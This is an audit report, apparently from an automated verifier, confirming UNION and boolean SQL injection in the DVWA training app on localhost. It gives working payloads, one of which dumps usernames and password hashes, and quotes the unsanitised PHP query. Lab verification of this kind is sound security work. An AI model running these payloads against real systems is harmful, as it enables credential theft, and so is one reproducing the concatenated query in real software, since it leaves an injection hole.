# H1 Independent Audit — SQL Injection at vulnerabilities/sqli/

**Hypothesis:** The user-ID lookup field at `vulnerabilities/sqli/` concatenates the `id` parameter into a SQL query without sanitization, enabling classic UNION-based SQL injection.

**Auditor method:** Independent live reproduction (no verifier evidence consulted). Own payloads and success criteria.

**Target:** `http://localhost:4280` (DVWA), security level **low**, authenticated as `admin` / `password`.

---

## Setup (independent)

1. GET `/login.php`, extract `user_token` CSRF.
2. POST login with `admin` / `password` + token; confirmed session via page title "Welcome" and Logout link.
3. POST `/security.php` with `security=low` (session cookie `security=low`).

## Success criteria (defined before testing)

- **Baseline:** `id=1` returns a single expected user row only.
- **Confirmed injection if:** attacker-controlled UNION columns appear in the response body as First name / Surname, and/or multi-row dumps / DB metadata that a single-id lookup cannot produce.

## Baseline

```
GET /vulnerabilities/sqli/?id=1&Submit=Submit
```

Observed one `<pre>` block:

```
ID: 1
First name: admin
Surname: admin
```

## Independent payload 1 — marker UNION (primary)

```
GET /vulnerabilities/sqli/?id=1%27+UNION+SELECT+%27AUDIT_MARKER_A%27%2C%27AUDIT_MARKER_B%27--+-+&Submit=Submit
```

Literal `id` value: `1' UNION SELECT 'AUDIT_MARKER_A','AUDIT_MARKER_B'-- -`

Observed two result blocks, including:

```
First name: AUDIT_MARKER_A
Surname: AUDIT_MARKER_B
```

**Result:** Attacker-chosen strings rendered as query output columns → classic UNION SQLi confirmed.

## Independent payload 2 — metadata extraction

```
id = 1' UNION SELECT version(),database()-- -
```

Observed second row:

```
First name: 10.1.26-MariaDB-0+deb9u1
Surname: dvwa
```

**Result:** Live DBMS version and schema name extracted via injection.

## Independent payload 3 — credential dump

```
id = 1' UNION SELECT user,password FROM users-- -
```

Observed six rows, including password hashes, e.g.:

```
First name: admin
Surname: 5f4dcc3b5aa765d61d8327deb882cf99
...
First name: gordonb
Surname: e99a18c428cb38d5f260853678922e03
...
```

**Result:** Full `users` table credentials readable via UNION.

## Independent payload 4 — boolean / tautology

```
id = 1' OR '1'='1'-- -
```

Observed five first-name/surname pairs (all application users), not a single-id match.

## Source cross-check (ground truth, not verifier evidence)

`targets/dvwa/vulnerabilities/sqli/source/low.php` builds:

```php
$id = $_REQUEST[ 'id' ];
$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
```

No escaping or parameterization on low security — matches live behavior.

---

## Verdict

**audited-confirmed**

UNION-based (and boolean) SQL injection on `id` at `vulnerabilities/sqli/` is independently reproducible at security=low. Marker strings, MariaDB version/database name, and user password hashes were all extracted with auditor-chosen payloads.
